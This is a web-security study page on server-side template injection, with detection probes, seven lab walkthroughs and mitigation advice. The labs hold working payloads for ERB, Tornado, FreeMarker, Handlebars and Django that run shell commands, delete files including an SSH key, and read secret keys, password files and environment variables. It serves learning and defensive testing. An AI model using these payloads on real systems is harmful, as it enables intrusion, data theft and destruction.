[Home](../README.md) / [Web security](README.md) / Injection

# Server-side template injection (SSTI)

| Reference | Details |
|---|---|
| **Summary** | User input is embedded in a server-side template and evaluated by the template engine. |
| **Impact** | Disclosure of server data and remote code execution. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Email templates, custom pages, preview functions, reflected parameters |
| **Tools** | Burp Suite, Tplmap |
| **Remediation** | Pass user input to templates as data and never as part of the template. |
| **Practice** | 7 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Method](#method) · [Labs](#labs) · [List environment variables (Java)](#list-environment-variables-java) · [Mitigation](#mitigation)

## Description

Templates fill pages with data. For example, one template shows "Hello Zeeshan" to one user and "Hello Ali" to another.

- **Safe:** the name is passed to the template as data.
- **Unsafe:** the name is joined into the template itself. An attacker can then enter template code, and the server runs it.

## Impact

- Remote code execution in many template engines.
- Disclosure of files, passwords and secret keys.
- Possible server compromise and access to internal systems.

## Method

1. **Detect:** enter a calculation and look for `49` in the reply. Check both plain text and code contexts:

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
```

2. **Identify:** find the template engine from error messages or by comparing which test works.
3. **Exploit:** use the documentation or a known payload for that engine.

## Labs

Select a lab to open its steps.

In most labs the goal is to delete `/home/carlos/morale.txt`.

<details>
<summary><b>Lab 1: Basic SSTI (ERB, Ruby)</b></summary>

**Goal:** Delete the file.

**Method:** The `message` parameter is embedded in the template.

**Steps**

1. Open the first product. The URL contains `message=Unfortunately...`.
2. Change it to `<%= 7*7 %>`, URL-encoded. The page shows `49`.
3. Run a harmless command:

```text
<%= system("id") %>
```

4. Delete the file:

```text
<%= system("rm /home/carlos/morale.txt") %>
```

</details>

<details>
<summary><b>Lab 2: Code context (Tornado, Python)</b></summary>

**Goal:** Delete the file.

**Method:** The input is already inside a template expression, so the payload closes it before adding new code.

**Steps**

1. Log in, post a comment and choose a preferred name. The request contains `user.name`.
2. Send that request to Repeater and change the value to:

```text
user.name}}{{7*7}}
```

3. Reload the comment. Your name is followed by `49`.
4. Send an invalid value. The error reveals Tornado.
5. Run a command, then reload the comment:

```text
user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

</details>

<details>
<summary><b>Lab 3: Using documentation (FreeMarker, Java)</b></summary>

**Goal:** Delete the file.

**Method:** The error message identifies the template engine, and its documentation shows which functions execute code.

**Steps**

1. Edit a product template and add `${foobar}`. The error names FreeMarker.
2. In the documentation, find the `Execute` class, which runs commands.
3. Add this to the template and save:

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```

</details>

<details>
<summary><b>Lab 4: Unknown language with a known exploit (Handlebars)</b></summary>

**Goal:** Delete the file.

**Method:** The template engine is identified by its error message, and a published payload applies.

**Steps**

1. Put test characters such as `${{<%[%'"}}%\` in `message`. The error names Handlebars.
2. Search for a Handlebars SSTI payload.
3. Use this one, URL-encoded:

```text
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

</details>

<details>
<summary><b>Lab 5: Information disclosure (Django)</b></summary>

**Goal:** Read the framework's secret key.

**Method:** The `settings` object is accessible from the template.

**Steps**

1. Edit a template and add an invalid expression. The error reveals Django.
2. Add `{% debug %}` to list the available objects. `settings` is there.
3. Read the key and submit it:

```text
{{ settings.SECRET_KEY }}
```

</details>

<details>
<summary><b>Lab 6: Sandboxed environment (FreeMarker)</b></summary>

**Goal:** Read `my_password.txt` in the home folder of `carlos`.

**Method:** `Execute` is blocked, but the `product` object provides access to Java file functions.

**Steps**

1. Edit a template and confirm that you can use `product`.
2. Use this payload:

```text
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

3. The reply is a list of numbers. Convert them from ASCII codes to text.
4. Submit the password.

</details>

<details>
<summary><b>Lab 7: Custom exploit</b></summary>

**Goal:** Delete `/home/carlos/.ssh/id_rsa`.

**Method:** Application methods are callable from the template. One reads files and another deletes them.

**Steps**

1. Upload an invalid avatar. The error reveals `user.setAvatar()` and the file `/home/carlos/User.php`.
2. Change the preferred name value to read that file through your avatar:

```text
user.setAvatar('/home/carlos/User.php','image/png')
```

3. Reload your comment, then open your avatar. It contains the source code.
4. The code shows `gdprDelete()`, which deletes the avatar file.
5. Set the avatar to the target:

```text
user.setAvatar('/home/carlos/.ssh/id_rsa','image/png')
```

6. Reload the comment, change the value to `user.gdprDelete()` and reload it again.

</details>

## List environment variables (Java)

```text
${T(java.lang.System).getenv()}
```

## Mitigation

- Use templates without logic where possible.
- Do not let users edit or submit templates.
- Pass user input as data only.

---

Previous: [HTML injection](15-html-injection.md) | Next: [CRLF injection](17-crlf-injection.md)
